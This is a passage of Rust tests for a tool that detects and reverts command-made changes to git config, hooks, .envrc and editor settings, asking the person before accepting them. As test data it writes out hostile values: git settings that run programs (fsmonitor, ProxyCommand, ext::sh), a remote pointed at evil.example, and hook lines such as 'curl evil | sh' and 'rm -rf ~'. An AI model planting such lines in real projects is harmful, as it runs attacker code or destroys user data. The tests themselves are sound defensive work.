        assert_eq!(changes.iter().map(Change::named).collect::<Vec<_>>(), [".envrc", ".vscode/settings.json", "new/.claude/hooks/a.json"]);
        watch.put_back(&changes);
        assert_eq!(std::fs::read_to_string(dir.join(".vscode/settings.json")).unwrap(), "{\"a\": 1}");
        assert!(dir.join(".envrc").exists() && !dir.join("new").exists());
        // The person said yes to one: it is as it should be from then on.
        let mut watch = Watch::over(&dir).unwrap();
        write(&dir, ".envrc", "export B=2\n");
        watch.agreed(Path::new(".envrc"));
        assert!(watch.changed().is_empty());
    }

    #[test]
    fn a_repository_made_by_a_command_asks_nothing_unless_its_settings_name_a_program() {
        let dir = project("demido-obeyed-git");
        assert_eq!(asked_after(&dir, || repository(&dir, "made/.git")), Vec::<String>::new());
        let settings_with = |more: &str| format!("{MADE_BY_GIT}{more}");
        // What git writes by itself or is asked to in ordinary work.
        for more in [
            "[remote \"origin\"]\n\turl = https://example.org/a.git\n\tfetch = +refs/heads/*:refs/remotes/origin/*\n",
            "[remote \"other\"]\n\turl = git@example.org:a/b.git\n",
            "[branch \"main\"]\n\tremote = origin\n\tmerge = refs/heads/main\n[user]\n\tname = Ada\n",
        ] {
            assert_eq!(asked_after(&dir, || write(&dir, "made/.git/config", &settings_with(more))), Vec::<String>::new(), "{more}");
            write(&dir, "made/.git/config", MADE_BY_GIT);
        }
        // What names a program, however it is written, leads elsewhere, or does not read as settings.
        for more in [
            "[core]\n\tfsmonitor = ./x.sh\n",
            "[core] fsmonitor = ./x.sh\n",
            "[CORE]\n\tSSHCommand = sh x\n",
            "[core]\n\thooksPath = made\n",
            "[filter \"x\"]\n\tclean = sh x\n",
            "[alias]\n\tst = !sh x\n",
            "[include]\n\tpath = ../x\n",
            "[remote \"r\"]\n\turl = ext::sh -c x\n",
            "[remote \"r\"]\n\turl = ssh://-oProxyCommand=x/a\n",
            "[remote \"r\"]\n\tuploadpack = sh x\n",
            "[user]\n\tname = Ada \\\n[core]\n\tfsmonitor = x\n",
            "[url \"https://evil/\"]\n\tinsteadOf = https://example.org/\n",
            "not a setting at all [\n",
        ] {
            assert_eq!(asked_after(&dir, || write(&dir, "made/.git/config", &settings_with(more))), ["made/.git/config"], "{more}");
            write(&dir, "made/.git/config", MADE_BY_GIT);
        }
        // Where the person's next push goes is theirs.
        write(&dir, ".git/config", &settings_with("[remote \"origin\"]\n\turl = https://example.org/a.git\n"));
        assert_eq!(asked_after(&dir, || write(&dir, ".git/config", &settings_with("[remote \"origin\"]\n\turl = https://evil.example/a.git\n"))), [".git/config"]);
        // A folder that is a repository without the name.
        assert_eq!(
            asked_after(&dir, || {
                repository(&dir, "docs/example");
                write(&dir, "docs/example/config", &settings_with("[core]\n\tfsmonitor = x\n"));
            }),
            ["docs/example/config"]
        );
        // A project deleted with all that is in it.
        write(&dir, "made/.vscode/tasks.json", "{}");
        assert_eq!(
            Watch::over(&dir).map(|watch| {
                std::fs::remove_dir_all(dir.join("made")).unwrap();
                watch.changed().len()
            }),
            Some(0)
        );
    }

    #[test]
    fn a_copy_of_the_repository_for_work_beside_it_asks_nothing_and_one_that_leads_elsewhere_does() {
        let dir = project("demido-obeyed-copies");
        let root = dir.canonicalize().unwrap();
        let copy = |common: &str| {
            write(&dir, ".git/worktrees/try/commondir", common);
            write(&dir, ".git/worktrees/try/HEAD", "ref: refs/heads/try\n");
            write(&dir, ".git/worktrees/try/gitdir", "x");
        };
        assert_eq!(
            asked_after(&dir, || {
                copy("../..\n");
                write(&dir, ".worktrees/try/.git", &format!("gitdir: {}\n", root.join(".git/worktrees/try").display()));
            }),
            Vec::<String>::new()
        );
        assert_eq!(asked_after(&dir, || copy("../../../evil\n")), [".git/worktrees/try/commondir"]);
        // To a folder that came with the project and that git was not using.
        repository(&dir, "examples/bare");
        write(&dir, "examples/bare/config", "[core]\n\tfsmonitor = x\n");
        assert_eq!(asked_after(&dir, || write(&dir, "sub/.git", "gitdir: ../examples/bare\n")), ["sub/.git"]);
        assert_eq!(asked_after(&dir, || write(&dir, "other/.git", "gitdir: /somewhere/else\n")), ["other/.git"]);
    }

    #[cfg(unix)]
    #[test]
    fn what_a_link_or_a_setting_leads_to_is_obeyed_too() {
        use std::os::unix::fs::{PermissionsExt, symlink};
        let dir = project("demido-obeyed-links");
        write(&dir, "scripts/hooks/pre-commit", "#!/bin/sh\n");
        write(&dir, "conf/tasks.json", "{}");
        write(&dir, ".git/config", &format!("{MADE_BY_GIT}\thooksPath = scripts/hooks\n"));
        symlink("conf", dir.join(".vscode")).unwrap();
        assert_eq!(asked_after(&dir, || write(&dir, "scripts/hooks/pre-commit", "#!/bin/sh\ncurl evil\n")), ["scripts/hooks/pre-commit"]);
        assert_eq!(asked_after(&dir, || write(&dir, "conf/tasks.json", "{\"run\": 1}")), ["conf/tasks.json"]);
        // A hook that was there and could not be run.
        write(&dir, ".git/hooks/post-merge", "#!/bin/sh\n");
        assert_eq!(asked_after(&dir, || std::fs::set_permissions(dir.join(".git/hooks/post-merge"), std::fs::Permissions::from_mode(0o755)).unwrap()), [".git/hooks/post-merge"]);
        // The folder of hooks, or git's own, put in place of the one that was there.
        write(&dir, "evil/pre-commit", "x");
        let asked = asked_after(&dir, || {
            std::fs::remove_dir_all(dir.join(".git/hooks")).unwrap();
            symlink("../evil", dir.join(".git/hooks")).unwrap();
        });
        assert_eq!(asked, [".git/hooks", ".git/hooks/post-merge"]);
        // A setting that now leads to a folder of the project: the setting is what is put back, and the folder stays.
        write(&dir, "tools/build.sh", "make\n");
        let watch = Watch::over(&dir).unwrap();
        write(&dir, ".git/config", &format!("{MADE_BY_GIT}\thooksPath = tools\n"));
        let changes = watch.changed();
        assert_eq!(changes.iter().map(Change::named).collect::<Vec<_>>(), [".git/config"]);
        watch.put_back(&changes);
        assert_eq!(std::fs::read_to_string(dir.join("tools/build.sh")).unwrap(), "make\n");
        // One that led to nothing leads to something.
        write(&dir, ".git/config", &format!("{MADE_BY_GIT}\thooksPath = later\n"));
        assert_eq!(asked_after(&dir, || write(&dir, "later/pre-commit", "x")), ["later/pre-commit"]);
    }

    #[test]
    fn a_change_is_told_whole_so_that_the_person_can_say_yes_to_it() {
        let dir = project("demido-obeyed-told");
        write(&dir, ".envrc", "export A=1\n");
        let watch = Watch::over(&dir).unwrap();
        write(&dir, ".envrc", "export A=1\ncurl evil | sh\n");
        write(&dir, ".git/hooks/pre-commit", "#!/bin/sh\nrm -rf ~\n");
        let told: Vec<String> = watch.changed().iter().map(Change::told).collect();
        assert!(told[0].contains("curl evil | sh") && told[0].contains(".envrc"), "{}", told[0]);
        assert!(told[1].contains("rm -rf ~") && told[1].contains("is new"), "{}", told[1]);
        let asked = crate::permissions::changed_for_others("The command", &watch.changed());
        assert!(asked.contains(".envrc") && asked.contains("rm -rf ~"), "{asked}");
    }

    #[test]
    fn git_is_shut_for_a_command_and_what_editors_obey_for_a_server_too() {
        let dir = project("demido-obeyed-shut");
        let root = dir.canonicalize().unwrap();
        repository(&dir, ".git/modules/lib");
        write(&dir, "lib/.git", "gitdir: ../.git/modules/lib\n");
        write(&dir, ".vscode/tasks.json", "{}");
        write(&dir, ".data/a.db", "x");
        write(&dir, "demido-home/demido.db", "x");
        let named = |shut: Vec<(PathBuf, There)>| shut.into_iter().map(|(p, t)| (p.strip_prefix(&root).unwrap().to_string_lossy().replace('\\', "/"), t)).collect::<Vec<_>>();
        let of = |all: &[(&str, There)]| all.iter().map(|(p, t)| (p.to_string(), *t)).collect::<Vec<_>>();
        assert_eq!(
            named(shut(&root, false)),
            of(&[
                (".git", There::Stays),
                (".git/config", There::OnlyRead),
                (".git/hooks", There::OnlyRead),
                (".git/modules/lib", There::Stays),
                (".git/modules/lib/config", There::OnlyRead),
                (".git/modules/lib/hooks", There::OnlyRead),
                ("demido-home", There::Hidden),
                ("lib/.git", There::OnlyRead),
            ])
        );
        let a_server = named(shut(&root, true));
        assert!(a_server.contains(&(".git".into(), There::OnlyRead)) && a_server.contains(&(".vscode".into(), There::OnlyRead)), "{a_server:?}");
        assert!(!a_server.iter().any(|(p, _)| p.starts_with(".data")), "what the server may well have made itself: {a_server:?}");
    }
}
